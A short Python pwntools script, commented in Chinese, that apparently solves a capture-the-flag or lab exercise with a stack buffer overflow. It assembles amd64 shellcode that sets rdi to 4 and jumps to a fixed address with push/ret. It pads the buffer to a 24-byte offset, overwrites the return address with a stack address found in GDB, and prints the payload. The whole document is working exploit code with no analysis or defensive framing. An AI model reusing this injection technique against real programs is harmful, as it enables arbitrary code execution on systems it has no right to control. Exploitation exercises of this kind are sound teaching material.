import sys
import struct
from pwn import *

# 设定架构为 64 位
context.arch = 'amd64'

# 1. 使用汇编器将汇编转成机器码
# 利用 push 压入绝对地址 + ret，完美避开 call 的 32 位偏移限制
shellcode = asm('''
    push 4
    pop rdi
    push 0x401a87
    ret
''')

# 2. 你的栈地址（请确保是你在 GDB 里最新的断点查到的地址！）
stack_addr = 0x721000800fd0 

# 3. 计算填充：总偏移 24 字节 - shellcode 长度 (9字节) = 15 个 'A'
padding = b'A' * (24 - len(shellcode))

# 4. 覆盖返回地址
ret_addr = struct.pack('<Q', stack_addr)

# 5. 组装
payload = shellcode + padding + ret_addr

# 写出到标准输出
sys.stdout.buffer.write(payload)